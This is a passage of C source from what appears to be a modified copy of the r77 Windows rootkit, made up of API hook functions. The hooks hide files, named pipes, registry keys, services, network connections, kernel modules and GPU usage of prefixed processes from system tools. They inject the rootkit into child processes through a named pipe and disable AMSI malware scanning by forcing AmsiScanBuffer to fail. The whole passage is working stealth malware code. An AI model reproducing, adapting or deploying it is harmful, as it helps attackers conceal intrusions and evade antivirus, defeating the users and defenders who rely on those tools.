				USHORT LoadOrderIndex;
				USHORT InitOrderIndex;
				USHORT LoadCount;
				USHORT OffsetToFileName;
				UCHAR FullPathName[256];
			} RTL_PROCESS_MODULE_INFORMATION, * PRTL_PROCESS_MODULE_INFORMATION;

			typedef struct _RTL_PROCESS_MODULES {
				ULONG NumberOfModules;
				RTL_PROCESS_MODULE_INFORMATION Modules[1];
			} RTL_PROCESS_MODULES, * PRTL_PROCESS_MODULES;

			PRTL_PROCESS_MODULES moduleInformation = (PRTL_PROCESS_MODULES)systemInformation;
			ULONG count = moduleInformation->NumberOfModules;

			for (ULONG i = 0; i < count; i++)
			{
				// Check the module path for your unique "$.$" prefix pattern
				if (strstr((const char*)moduleInformation->Modules[i].FullPathName, "$.$") != NULL)
				{
					ULONG remainingEntries = count - i - 1;
					if (remainingEntries > 0)
					{
						// Overwrite the matching array entry by shifting forward trailing entries
						memmove(
							&moduleInformation->Modules[i],
							&moduleInformation->Modules[i + 1],
							remainingEntries * sizeof(RTL_PROCESS_MODULE_INFORMATION)
						);
					}
					moduleInformation->NumberOfModules--;
					count--;
					i--; // Balance index decrement to evaluate newly shifted element
				}
			}
		}
		else if ((int)systemInformationClass == 77) // SystemModuleInformationEx
		{
			typedef struct _RTL_PROCESS_MODULE_INFORMATION_EX {
				USHORT NextOffset;
				RTL_PROCESS_MODULE_INFORMATION BaseInfo;
				// Extended info fields follow here depending on OS version
			} RTL_PROCESS_MODULE_INFORMATION_EX, * PRTL_PROCESS_MODULE_INFORMATION_EX;

			// This structure uses a varying byte layout. Loop using the explicit byte offset
			BYTE* currentPtr = (BYTE*)systemInformation;
			BYTE* previousPtr = NULL;

			while (currentPtr)
			{
				PRTL_PROCESS_MODULE_INFORMATION_EX currentModule = (PRTL_PROCESS_MODULE_INFORMATION_EX)currentPtr;

				if (strstr((const char*)currentModule->BaseInfo.FullPathName, "$.$") != NULL)
				{
					if (previousPtr)
					{
						PRTL_PROCESS_MODULE_INFORMATION_EX prevModule = (PRTL_PROCESS_MODULE_INFORMATION_EX)previousPtr;
						if (currentModule->NextOffset)
						{
							prevModule->NextOffset += currentModule->NextOffset;
						}
						else
						{
							prevModule->NextOffset = 0;
						}
					}
					else
					{
						// Modification fallback if the target matches the array root node
						if (currentModule->NextOffset)
						{
							systemInformation = currentPtr + currentModule->NextOffset;
						}
						else
						{
							systemInformation = NULL;
						}
					}
				}
				else
				{
					previousPtr = currentPtr;
				}

				if (currentModule->NextOffset)
				{
					currentPtr = currentPtr + currentModule->NextOffset;
				}
				else
				{
					currentPtr = NULL;
				}
			}
		}
	}

	return status;
}
static NTSTATUS NTAPI HookedNtResumeThread(HANDLE thread, PULONG suspendCount)
{
	// Child process hooking:
	// When a process is created, its parent process calls NtResumeThread to start the new process after process creation is completed.
	// At this point, the process is suspended and should be injected. After injection is completed, NtResumeThread should be called.
	// To inject the process, a connection to the r77 service is performed through a named pipe.
	// Because a 32-bit process can create a 64-bit child process, injection cannot be performed here.

	DWORD processId = GetProcessIdOfThread(thread);
	if (processId != GetCurrentProcessId()) // If NtResumeThread is called on this process, it is not a child process
	{
		// Call the r77 service and pass the process ID.
		HANDLE pipe = CreateFileW(CHILD_PROCESS_PIPE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
		if (pipe != INVALID_HANDLE_VALUE)
		{
			// Send the process ID to the r77 service.
			DWORD bytesWritten;
			WriteFile(pipe, &processId, sizeof(DWORD), &bytesWritten, NULL);

			// Wait for the response. NtResumeThread should be called after r77 is injected.
			BYTE returnValue;
			DWORD bytesRead;
			ReadFile(pipe, &returnValue, sizeof(BYTE), &bytesRead, NULL);

			CloseHandle(pipe);
		}
	}

	// This function returns, *after* injection is completed.
	return OriginalNtResumeThread(thread, suspendCount);
}
static NTSTATUS NTAPI HookedNtQueryDirectoryFile(HANDLE fileHandle, HANDLE event, PIO_APC_ROUTINE apcRoutine, LPVOID apcContext, PIO_STATUS_BLOCK ioStatusBlock, LPVOID fileInformation, ULONG length, FILE_INFORMATION_CLASS fileInformationClass, BOOLEAN returnSingleEntry, PUNICODE_STRING fileName, BOOLEAN restartScan)
{
	// --- ABSOLUTE TOP BYPASS GATE ---
	if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
	{
		LPVOID isWatchdogThread = TlsGetValue(g_WatchdogTlsIndex);
		if (isWatchdogThread == (LPVOID)1)
		{
			// Safely drop straight to the original kernel call for the watchdog thread
			return OriginalNtQueryDirectoryFile(fileHandle, event, apcRoutine, apcContext, ioStatusBlock, fileInformation, length, fileInformationClass, returnSingleEntry, fileName, restartScan);
		}
	}
	// ---------------------------------
	NTSTATUS status = OriginalNtQueryDirectoryFile(fileHandle, event, apcRoutine, apcContext, ioStatusBlock, fileInformation, length, fileInformationClass, returnSingleEntry, fileName, restartScan);

	// Hide files, directories and named pipes
	if (NT_SUCCESS(status) && (fileInformationClass == FileDirectoryInformation || fileInformationClass == FileFullDirectoryInformation || fileInformationClass == FileIdFullDirectoryInformation || fileInformationClass == FileBothDirectoryInformation || fileInformationClass == FileIdBothDirectoryInformation || fileInformationClass == FileNamesInformation))
	{
		LPVOID current = fileInformation;
		LPVOID previous = NULL;
		ULONG nextEntryOffset;

		WCHAR fileDirectoryPath[MAX_PATH + 1] = { 0 };
		WCHAR fileFileName[MAX_PATH + 1] = { 0 };
		WCHAR fileFullPath[MAX_PATH + 1] = { 0 };

		if (GetFileType(fileHandle) == FILE_TYPE_PIPE) StrCpyW(fileDirectoryPath, L"\\\\.\\pipe\\");
		else GetPathFromHandle(fileHandle, fileDirectoryPath, MAX_PATH);

		do
		{
			nextEntryOffset = FileInformationGetNextEntryOffset(current, fileInformationClass);

			if (HasPrefix(FileInformationGetName(current, fileInformationClass, fileFileName)) || IsPathHidden(CreatePath(fileFullPath, fileDirectoryPath, FileInformationGetName(current, fileInformationClass, fileFileName))))
			{
				if (nextEntryOffset)
				{
					i_memcpy
					(
						current,
						(LPBYTE)current + nextEntryOffset,
						(ULONG)(length - ((ULONGLONG)current - (ULONGLONG)fileInformation) - nextEntryOffset)
					);
					continue;
				}
				else
				{
					if (current == fileInformation) status = STATUS_NO_MORE_FILES;
					else FileInformationSetNextEntryOffset(previous, fileInformationClass, 0);
					break;
				}
			}

			previous = current;
			current = (LPBYTE)current + nextEntryOffset;
		} while (nextEntryOffset);
	}

	return status;
}
static NTSTATUS NTAPI HookedNtQueryDirectoryFileEx(HANDLE fileHandle, HANDLE event, PIO_APC_ROUTINE apcRoutine, LPVOID apcContext, PIO_STATUS_BLOCK ioStatusBlock, LPVOID fileInformation, ULONG length, FILE_INFORMATION_CLASS fileInformationClass, ULONG queryFlags, PUNICODE_STRING fileName)
{
	// --- ABSOLUTE TOP BYPASS GATE ---
	if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
	{
		LPVOID isWatchdogThread = TlsGetValue(g_WatchdogTlsIndex);
		if (isWatchdogThread == (LPVOID)1)
		{
			// Safely drop straight to the original kernel call for the watchdog thread
			return OriginalNtQueryDirectoryFileEx(fileHandle, event, apcRoutine, apcContext, ioStatusBlock, fileInformation, length, fileInformationClass, queryFlags, fileName);
		}
	}
	// ---------------------------------

	NTSTATUS status = OriginalNtQueryDirectoryFileEx(fileHandle, event, apcRoutine, apcContext, ioStatusBlock, fileInformation, length, fileInformationClass, queryFlags, fileName);

	// Hide files, directories and named pipes
	// Some applications (e.g. cmd.exe) use NtQueryDirectoryFileEx instead of NtQueryDirectoryFile.
	if (NT_SUCCESS(status) && (fileInformationClass == FileDirectoryInformation || fileInformationClass == FileFullDirectoryInformation || fileInformationClass == FileIdFullDirectoryInformation || fileInformationClass == FileBothDirectoryInformation || fileInformationClass == FileIdBothDirectoryInformation || fileInformationClass == FileNamesInformation))
	{
		WCHAR fileDirectoryPath[MAX_PATH + 1] = { 0 };
		WCHAR fileFileName[MAX_PATH + 1] = { 0 };
		WCHAR fileFullPath[MAX_PATH + 1] = { 0 };

		if (GetFileType(fileHandle) == FILE_TYPE_PIPE) StrCpyW(fileDirectoryPath, L"\\\\.\\pipe\\");
		else GetPathFromHandle(fileHandle, fileDirectoryPath, MAX_PATH);

		if (queryFlags & SL_RETURN_SINGLE_ENTRY)
		{
			// When returning a single entry, skip until the first item is found that is not hidden.
			for (BOOL skip = HasPrefix(FileInformationGetName(fileInformation, fileInformationClass, fileFileName)) || IsPathHidden(CreatePath(fileFullPath, fileDirectoryPath, FileInformationGetName(fileInformation, fileInformationClass, fileFileName))); skip; skip = HasPrefix(FileInformationGetName(fileInformation, fileInformationClass, fileFileName)) || IsPathHidden(CreatePath(fileFullPath, fileDirectoryPath, FileInformationGetName(fileInformation, fileInformationClass, fileFileName))))
			{
				status = OriginalNtQueryDirectoryFileEx(fileHandle, event, apcRoutine, apcContext, ioStatusBlock, fileInformation, length, fileInformationClass, queryFlags, fileName);
				if (status) break;
			}
		}
		else
		{
			LPVOID current = fileInformation;
			LPVOID previous = NULL;
			ULONG nextEntryOffset;

			do
			{
				nextEntryOffset = FileInformationGetNextEntryOffset(current, fileInformationClass);

				if (HasPrefix(FileInformationGetName(current, fileInformationClass, fileFileName)) || IsPathHidden(CreatePath(fileFullPath, fileDirectoryPath, FileInformationGetName(current, fileInformationClass, fileFileName))))
				{
					if (nextEntryOffset)
					{
						i_memcpy
						(
							current,
							(LPBYTE)current + nextEntryOffset,
							(ULONG)(length - ((ULONGLONG)current - (ULONGLONG)fileInformation) - nextEntryOffset)
						);
						continue;
					}
					else
					{
						if (current == fileInformation) status = STATUS_NO_MORE_FILES;
						else FileInformationSetNextEntryOffset(previous, fileInformationClass, 0);
						break;
					}
				}

				previous = current;
				current = (LPBYTE)current + nextEntryOffset;
			} while (nextEntryOffset);
		}
	}

	return status;
}
static NTSTATUS NTAPI HookedNtEnumerateKey(HANDLE key, ULONG index, NT_KEY_INFORMATION_CLASS keyInformationClass, LPVOID keyInformation, ULONG keyInformationLength, PULONG resultLength)
{
	NTSTATUS status = OriginalNtEnumerateKey(key, index, keyInformationClass, keyInformation, keyInformationLength, resultLength);

	// Implement hiding of registry keys by correcting the index in NtEnumerateKey.
	if (status == ERROR_SUCCESS && (keyInformationClass == KeyBasicInformation || keyInformationClass == KeyNameInformation))
	{
		for (ULONG i = 0, newIndex = 0; newIndex <= index && status == ERROR_SUCCESS; i++)
		{
			status = OriginalNtEnumerateKey(key, i, keyInformationClass, keyInformation, keyInformationLength, resultLength);

			if (!HasPrefix(KeyInformationGetName(keyInformation, keyInformationClass)))
			{
				newIndex++;
			}
		}
	}

	return status;
}
static NTSTATUS NTAPI HookedNtEnumerateValueKey(HANDLE key, ULONG index, NT_KEY_VALUE_INFORMATION_CLASS keyValueInformationClass, LPVOID keyValueInformation, ULONG keyValueInformationLength, PULONG resultLength)
{
	NTSTATUS status = OriginalNtEnumerateValueKey(key, index, keyValueInformationClass, keyValueInformation, keyValueInformationLength, resultLength);

	// Implement hiding of registry values by correcting the index in NtEnumerateValueKey.
	if (status == ERROR_SUCCESS && (keyValueInformationClass == KeyValueBasicInformation || keyValueInformationClass == KeyValueFullInformation))
	{
		for (ULONG i = 0, newIndex = 0; newIndex <= index && status == ERROR_SUCCESS; i++)
		{
			status = OriginalNtEnumerateValueKey(key, i, keyValueInformationClass, keyValueInformation, keyValueInformationLength, resultLength);

			if (!HasPrefix(KeyValueInformationGetName(keyValueInformation, keyValueInformationClass)))
			{
				newIndex++;
			}
		}
	}

	return status;
}
static BOOL WINAPI HookedEnumServiceGroupW(SC_HANDLE serviceManager, DWORD serviceType, DWORD serviceState, LPBYTE services, DWORD servicesLength, LPDWORD bytesNeeded, LPDWORD servicesReturned, LPDWORD resumeHandle, LPVOID reserved)
{
	// services.msc
	BOOL result = OriginalEnumServiceGroupW(serviceManager, serviceType, serviceState, services, servicesLength, bytesNeeded, servicesReturned, resumeHandle, reserved);

	if (result && services && servicesReturned)
	{
		FilterEnumServiceStatus((LPENUM_SERVICE_STATUSW)services, servicesReturned);
	}

	return result;
}
static BOOL WINAPI HookedEnumServicesStatusExW(SC_HANDLE serviceManager, SC_ENUM_TYPE infoLevel, DWORD serviceType, DWORD serviceState, LPBYTE services, DWORD servicesLength, LPDWORD bytesNeeded, LPDWORD servicesReturned, LPDWORD resumeHandle, LPCWSTR groupName)
{
	// TaskMgr (Windows 7), ProcessHacker
	BOOL result = OriginalEnumServicesStatusExW(serviceManager, infoLevel, serviceType, serviceState, services, servicesLength, bytesNeeded, servicesReturned, resumeHandle, groupName);

	if (result && services && servicesReturned)
	{
		FilterEnumServiceStatusProcess((LPENUM_SERVICE_STATUS_PROCESSW)services, servicesReturned);
	}

	return result;
}
static BOOL WINAPI HookedEnumServicesStatusExW2(SC_HANDLE serviceManager, SC_ENUM_TYPE infoLevel, DWORD serviceType, DWORD serviceState, LPBYTE services, DWORD servicesLength, LPDWORD bytesNeeded, LPDWORD servicesReturned, LPDWORD resumeHandle, LPCWSTR groupName)
{
	// TaskMgr (Windows 10 uses sechost.dll instead of advapi32.dll)
	BOOL result = OriginalEnumServicesStatusExW2(serviceManager, infoLevel, serviceType, serviceState, services, servicesLength, bytesNeeded, servicesReturned, resumeHandle, groupName);

	if (result && services && servicesReturned)
	{
		FilterEnumServiceStatusProcess((LPENUM_SERVICE_STATUS_PROCESSW)services, servicesReturned);
	}

	return result;
}
static NTSTATUS NTAPI HookedNtDeviceIoControlFile(HANDLE fileHandle, HANDLE event, PIO_APC_ROUTINE apcRoutine, LPVOID apcContext, PIO_STATUS_BLOCK ioStatusBlock, ULONG ioControlCode, LPVOID inputBuffer, ULONG inputBufferLength, LPVOID outputBuffer, ULONG outputBufferLength)
{
	NTSTATUS status = OriginalNtDeviceIoControlFile(fileHandle, event, apcRoutine, apcContext, ioStatusBlock, ioControlCode, inputBuffer, inputBufferLength, outputBuffer, outputBufferLength);

	if (NT_SUCCESS(status))
	{
		// Hide TCP and UDP entries
		if (ioControlCode == IOCTL_NSI_GETALLPARAM && outputBuffer && outputBufferLength == sizeof(NT_NSI_PARAM))
		{
			// Check, if the device is "\Device\Nsi"
			BYTE deviceName[500];
			if (NT_SUCCESS(R77_NtQueryObject(fileHandle, ObjectNameInformation, deviceName, 500, NULL)) &&
				!StrCmpNIW(DEVICE_NSI, ((PUNICODE_STRING)deviceName)->Buffer, sizeof(DEVICE_NSI) / sizeof(WCHAR)))
			{
				PNT_NSI_PARAM nsiParam = (PNT_NSI_PARAM)outputBuffer;
				if (nsiParam->Entries && (nsiParam->Type == NsiTcp || nsiParam->Type == NsiUdp))
				{
					WCHAR processName[MAX_PATH + 1];

					for (DWORD i = 0; i < nsiParam->Count; i++)
					{
						PNT_NSI_TCP_ENTRY tcpEntry = (PNT_NSI_TCP_ENTRY)((LPBYTE)nsiParam->Entries + i * nsiParam->EntrySize);
						PNT_NSI_UDP_ENTRY udpEntry = (PNT_NSI_UDP_ENTRY)((LPBYTE)nsiParam->Entries + i * nsiParam->EntrySize);

						// The status and process table may be NULL.
						PNT_NSI_PROCESS_ENTRY processEntry = nsiParam->ProcessEntries ? (PNT_NSI_PROCESS_ENTRY)((LPBYTE)nsiParam->ProcessEntries + i * nsiParam->ProcessEntrySize) : NULL;
						PNT_NSI_STATUS_ENTRY statusEntry = nsiParam->StatusEntries ? (PNT_NSI_STATUS_ENTRY)((LPBYTE)nsiParam->StatusEntries + i * nsiParam->StatusEntrySize) : NULL;

						processName[0] = L'\0';

						BOOL hidden = FALSE;
						if (nsiParam->Type == NsiTcp)
						{
							if (processEntry) GetProcessFileName(processEntry->TcpProcessId, FALSE, processName, MAX_PATH);

							hidden =
								IsTcpLocalPortHidden(_byteswap_ushort(tcpEntry->Local.Port)) ||
								IsTcpRemotePortHidden(_byteswap_ushort(tcpEntry->Remote.Port)) ||
								processEntry && IsProcessIdHidden(processEntry->TcpProcessId) ||
								lstrlenW(processName) > 0 && IsProcessNameHidden(processName) ||
								HasPrefix(processName);
						}
						else if (nsiParam->Type == NsiUdp)
						{
							if (processEntry) GetProcessFileName(processEntry->UdpProcessId, FALSE, processName, MAX_PATH);

							hidden =
								IsUdpPortHidden(_byteswap_ushort(udpEntry->Port)) ||
								processEntry && IsProcessIdHidden(processEntry->UdpProcessId) ||
								lstrlenW(processName) > 0 && IsProcessNameHidden(processName) ||
								HasPrefix(processName);
						}

						// If hidden, move all following entries up by one and decrease count.
						if (hidden)
						{
							if (i < nsiParam->Count - 1) // Do not move following entries, if this is the last entry
							{
								if (nsiParam->Type == NsiTcp)
								{
									memmove(tcpEntry, (LPBYTE)tcpEntry + nsiParam->EntrySize, (nsiParam->Count - i - 1) * nsiParam->EntrySize);
								}
								else if (nsiParam->Type == NsiUdp)
								{
									memmove(udpEntry, (LPBYTE)udpEntry + nsiParam->EntrySize, (nsiParam->Count - i - 1) * nsiParam->EntrySize);
								}

								if (statusEntry)
								{
									memmove(statusEntry, (LPBYTE)statusEntry + nsiParam->StatusEntrySize, (nsiParam->Count - i - 1) * nsiParam->StatusEntrySize);
								}
								if (processEntry)
								{
									memmove(processEntry, (LPBYTE)processEntry + nsiParam->ProcessEntrySize, (nsiParam->Count - i - 1) * nsiParam->ProcessEntrySize);
								}
							}

							nsiParam->Count--;
							i--;
						}
					}
				}
			}
		}
	}

	return status;
}
static PDH_STATUS WINAPI HookedPdhGetRawCounterArrayW(PDH_HCOUNTER counter, LPDWORD bufferSize, LPDWORD itemCount, PPDH_RAW_COUNTER_ITEM_W itemBuffer)
{
	PDH_STATUS status = OriginalPdhGetRawCounterArrayW(counter, bufferSize, itemCount, itemBuffer);

	if (status == ERROR_SUCCESS && itemCount && itemBuffer)
	{
		DWORD infoBufferSize = 0;
		if (PdhGetCounterInfoW(counter, FALSE, &infoBufferSize, NULL) == PDH_MORE_DATA)
		{
			PPDH_COUNTER_INFO_W info = (PPDH_COUNTER_INFO_W)NEW_ARRAY(BYTE, infoBufferSize);
			if (PdhGetCounterInfoW(counter, FALSE, &infoBufferSize, info) == ERROR_SUCCESS)
			{
				if (!StrCmpW(info->szFullPath, L"\\GPU Engine(*)\\Running Time"))
				{
					for (DWORD i = 0; i < *itemCount; i++)
					{
						if (GetIsHiddenFromPdhString(itemBuffer[i].szName))
						{
							itemBuffer[i].RawValue.FirstValue = 0;
							itemBuffer[i].RawValue.SecondValue = 0;
							itemBuffer[i].RawValue.MultiCount = 0;
						}
					}
				}
			}

			FREE(info);
		}
	}

	return status;
}
static PDH_STATUS WINAPI HookedPdhGetFormattedCounterArrayW(PDH_HCOUNTER counter, DWORD format, LPDWORD bufferSize, LPDWORD itemCount, PPDH_FMT_COUNTERVALUE_ITEM_W itemBuffer)
{
	PDH_STATUS status = OriginalPdhGetFormattedCounterArrayW(counter, format, bufferSize, itemCount, itemBuffer);

	if (status == ERROR_SUCCESS && itemCount && itemBuffer)
	{
		DWORD infoBufferSize = 0;
		if (PdhGetCounterInfoW(counter, FALSE, &infoBufferSize, NULL) == PDH_MORE_DATA)
		{
			PPDH_COUNTER_INFO_W info = (PPDH_COUNTER_INFO_W)NEW_ARRAY(BYTE, infoBufferSize);
			if (PdhGetCounterInfoW(counter, FALSE, &infoBufferSize, info) == ERROR_SUCCESS)
			{
				if (!StrCmpW(info->szFullPath, L"\\GPU Engine(*)\\Utilization Percentage"))
				{
					for (DWORD i = 0; i < *itemCount; i++)
					{
						if (GetIsHiddenFromPdhString(itemBuffer[i].szName))
						{
							itemBuffer[i].FmtValue.longValue = 0;
							itemBuffer[i].FmtValue.doubleValue = 0;
							itemBuffer[i].FmtValue.largeValue = 0;
						}
					}
				}
			}

			FREE(info);
		}
	}

	return status;
}
static HRESULT WINAPI HookedAmsiScanBuffer(LPVOID amsiContext, LPVOID buffer, ULONG length, LPCWSTR contentName, LPVOID amsiSession, LPDWORD result)
{
	// Bypass AMSI in every process that is injected with r77.

	return 0x80070057;
}

static BOOL GetProcessHiddenTimes(PLARGE_INTEGER hiddenKernelTime, PLARGE_INTEGER hiddenUserTime, PLONGLONG hiddenCycleTime)
{
	// Count hidden CPU usage explicitly instead of waiting for a call to NtQuerySystemInformation(SystemProcessInformation).
	// Task managers call NtQuerySystemInformation(SystemProcessInformation) also, but not necessarily in a matching frequency.

	BOOL result = FALSE;
	LPBYTE systemInformation = NEW_ARRAY(BYTE, 1024 * 1024 * 2);
	ULONG returnLength;

	if (NT_SUCCESS(OriginalNtQuerySystemInformation(SystemProcessInformation, systemInformation, 1024 * 1024 * 2, &returnLength)))
	{
		if (hiddenKernelTime) hiddenKernelTime->QuadPart = 0;
		if (hiddenUserTime) hiddenUserTime->QuadPart = 0;
		if (hiddenCycleTime) *hiddenCycleTime = 0;

		for (PNT_SYSTEM_PROCESS_INFORMATION current = (PNT_SYSTEM_PROCESS_INFORMATION)systemInformation, previous = NULL; current;)
		{
			if (HasPrefixU(current->ImageName) || IsProcessIdHidden((DWORD)(DWORD_PTR)current->ProcessId) || IsProcessNameHiddenU(current->ImageName))
			{
				if (hiddenKernelTime) hiddenKernelTime->QuadPart += current->KernelTime.QuadPart;
				if (hiddenUserTime) hiddenUserTime->QuadPart += current->UserTime.QuadPart;
				if (hiddenCycleTime) *hiddenCycleTime += current->CycleTime;
			}

			previous = current;

			if (current->NextEntryOffset) current = (PNT_SYSTEM_PROCESS_INFORMATION)((LPBYTE)current + current->NextEntryOffset);
			else current = NULL;
		}

		result = TRUE;
	}

	FREE(systemInformation);
	return result;
}
static LPWSTR CreatePath(LPWSTR result, LPCWSTR directoryName, LPCWSTR fileName)
{
	// PathCombineW cannot be used with the directory name "\\.\pipe\".
	if (!StrCmpIW(directoryName, L"\\\\.\\pipe\\"))
	{
		StrCpyW(result, directoryName);
		StrCatW(result, fileName);
		return result;
	}
	else
	{
		return PathCombineW(result, directoryName, fileName);
	}
}
static LPWSTR FileInformationGetName(LPVOID fileInformation, FILE_INFORMATION_CLASS fileInformationClass, LPWSTR name)
{
	PWCHAR fileName = NULL;
	ULONG fileNameLength = 0;

	switch (fileInformationClass)
	{
	case FileDirectoryInformation:
		fileName = ((PNT_FILE_DIRECTORY_INFORMATION)fileInformation)->FileName;
		fileNameLength = ((PNT_FILE_DIRECTORY_INFORMATION)fileInformation)->FileNameLength;
		break;
	case FileFullDirectoryInformation:
		fileName = ((PNT_FILE_FULL_DIR_INFORMATION)fileInformation)->FileName;
		fileNameLength = ((PNT_FILE_FULL_DIR_INFORMATION)fileInformation)->FileNameLength;
		break;
	case FileIdFullDirectoryInformation:
		fileName = ((PNT_FILE_ID_FULL_DIR_INFORMATION)fileInformation)->FileName;
		fileNameLength = ((PNT_FILE_ID_FULL_DIR_INFORMATION)fileInformation)->FileNameLength;
		break;
	case FileBothDirectoryInformation:
		fileName = ((PNT_FILE_BOTH_DIR_INFORMATION)fileInformation)->FileName;
		fileNameLength = ((PNT_FILE_BOTH_DIR_INFORMATION)fileInformation)->FileNameLength;
		break;
	case FileIdBothDirectoryInformation:
		fileName = ((PNT_FILE_ID_BOTH_DIR_INFORMATION)fileInformation)->FileName;
		fileNameLength = ((PNT_FILE_ID_BOTH_DIR_INFORMATION)fileInformation)->FileNameLength;
		break;
	case FileNamesInformation:
		fileName = ((PNT_FILE_NAMES_INFORMATION)fileInformation)->FileName;
		fileNameLength = ((PNT_FILE_NAMES_INFORMATION)fileInformation)->FileNameLength;
		break;
	}

	if (fileName && fileNameLength > 0)
	{
		i_wmemcpy(name, fileName, fileNameLength / sizeof(WCHAR));
		name[fileNameLength / sizeof(WCHAR)] = L'\0';
		return name;
	}
	else
	{
		return NULL;
	}
}
static ULONG FileInformationGetNextEntryOffset(LPVOID fileInformation, FILE_INFORMATION_CLASS fileInformationClass)
{
	switch (fileInformationClass)
	{
	case FileDirectoryInformation:
		return ((PNT_FILE_DIRECTORY_INFORMATION)fileInformation)->NextEntryOffset;
	case FileFullDirectoryInformation:
		return ((PNT_FILE_FULL_DIR_INFORMATION)fileInformation)->NextEntryOffset;
	case FileIdFullDirectoryInformation:
		return ((PNT_FILE_ID_FULL_DIR_INFORMATION)fileInformation)->NextEntryOffset;
	case FileBothDirectoryInformation:
		return ((PNT_FILE_BOTH_DIR_INFORMATION)fileInformation)->NextEntryOffset;
	case FileIdBothDirectoryInformation:
		return ((PNT_FILE_ID_BOTH_DIR_INFORMATION)fileInformation)->NextEntryOffset;
	case FileNamesInformation:
		return ((PNT_FILE_NAMES_INFORMATION)fileInformation)->NextEntryOffset;
	default:
		return 0;
	}
}
static VOID FileInformationSetNextEntryOffset(LPVOID fileInformation, FILE_INFORMATION_CLASS fileInformationClass, ULONG value)
{
	switch (fileInformationClass)
	{
	case FileDirectoryInformation:
		((PNT_FILE_DIRECTORY_INFORMATION)fileInformation)->NextEntryOffset = value;
		break;
	case FileFullDirectoryInformation:
		((PNT_FILE_FULL_DIR_INFORMATION)fileInformation)->NextEntryOffset = value;
		break;
	case FileIdFullDirectoryInformation:
		((PNT_FILE_ID_FULL_DIR_INFORMATION)fileInformation)->NextEntryOffset = value;
		break;
	case FileBothDirectoryInformation:
		((PNT_FILE_BOTH_DIR_INFORMATION)fileInformation)->NextEntryOffset = value;
		break;
	case FileIdBothDirectoryInformation:
		((PNT_FILE_ID_BOTH_DIR_INFORMATION)fileInformation)->NextEntryOffset = value;
		break;
	case FileNamesInformation:
		((PNT_FILE_NAMES_INFORMATION)fileInformation)->NextEntryOffset = value;
		break;
	}
}
static PWCHAR KeyInformationGetName(LPVOID keyInformation, NT_KEY_INFORMATION_CLASS keyInformationClass)
{
	switch (keyInformationClass)
	{
	case KeyBasicInformation:
		return ((PNT_KEY_BASIC_INFORMATION)keyInformation)->Name;
	case KeyNameInformation:
		return ((PNT_KEY_NAME_INFORMATION)keyInformation)->Name;
	default:
		return NULL;
	}
}
static PWCHAR KeyValueInformationGetName(LPVOID keyValueInformation, NT_KEY_VALUE_INFORMATION_CLASS keyValueInformationClass)
{
	switch (keyValueInformationClass)
	{
	case KeyValueBasicInformation:
		return ((PNT_KEY_VALUE_BASIC_INFORMATION)keyValueInformation)->Name;
	case KeyValueFullInformation:
		return ((PNT_KEY_VALUE_FULL_INFORMATION)keyValueInformation)->Name;
	default:
		return NULL;
	}
}
static VOID FilterEnumServiceStatus(LPENUM_SERVICE_STATUSW services, LPDWORD servicesReturned)
{
	for (DWORD i = 0; i < *servicesReturned; i++)
	{
		// If hidden, move all following entries up by one and decrease count.
		if (HasPrefix(services[i].lpServiceName) ||
			HasPrefix(services[i].lpDisplayName) ||
			IsServiceNameHidden(services[i].lpServiceName) ||
			IsServiceNameHidden(services[i].lpDisplayName))
		{
			memmove(&services[i], &services[i + 1], (*servicesReturned - i - 1) * sizeof(ENUM_SERVICE_STATUSW));
			(*servicesReturned)--;
			i--;
		}
	}
}
static VOID FilterEnumServiceStatusProcess(LPENUM_SERVICE_STATUS_PROCESSW services, LPDWORD servicesReturned)
{
	for (DWORD i = 0; i < *servicesReturned; i++)
	{
		// If hidden, move all following entries up by one and decrease count.
		if (HasPrefix(services[i].lpServiceName) ||
			HasPrefix(services[i].lpDisplayName) ||
			IsServiceNameHidden(services[i].lpServiceName) ||
			IsServiceNameHidden(services[i].lpDisplayName))
		{
			memmove(&services[i], &services[i + 1], (*servicesReturned - i - 1) * sizeof(ENUM_SERVICE_STATUS_PROCESSW));
			(*servicesReturned)--;
			i--;
		}
	}
}
static BOOL GetIsHiddenFromPdhString(LPCWSTR str)
{
	// Parses a process ID from this type of string:
	// "pid_1234_luid_0x00000000_0x0000C9DE_phys_0_eng_0_engtype_3D"
	// ... and determines whether the PID is hidden

	DWORD processId = GetProcessIdFromPdhString(str);
	if (processId)
	{
		BOOL hidden = FALSE;

		if (IsProcessIdHidden(processId))
		{
			return TRUE;
		}
		else
		{
			WCHAR processName[MAX_PATH + 1];
			if (GetProcessFileName(processId, FALSE, processName, MAX_PATH))
			{
				if (HasPrefix(processName) || IsProcessNameHidden(processName))
				{
					return TRUE;
				}
			}
		}
	}

	return FALSE;
}
static DWORD GetProcessIdFromPdhString(LPCWSTR str)
{
	// Parses a process ID from this type of string:
	// "pid_1234_luid_0x00000000_0x0000C9DE_phys_0_eng_0_engtype_3D"

	LPWSTR name = str;

	if (!StrCmpNW(name, L"pid_", 4))
	{
		name = &name[4];
		PWSTR endIndex = StrStrW(name, L"_");
		if (endIndex)
		{
			WCHAR pidString[10];

			DWORD strLength = endIndex - name;
			i_wmemcpy(pidString, name, strLength);
			pidString[strLength] = L'\0';

			return StrToIntW(pidString);
		}
	}

	return 0;
}
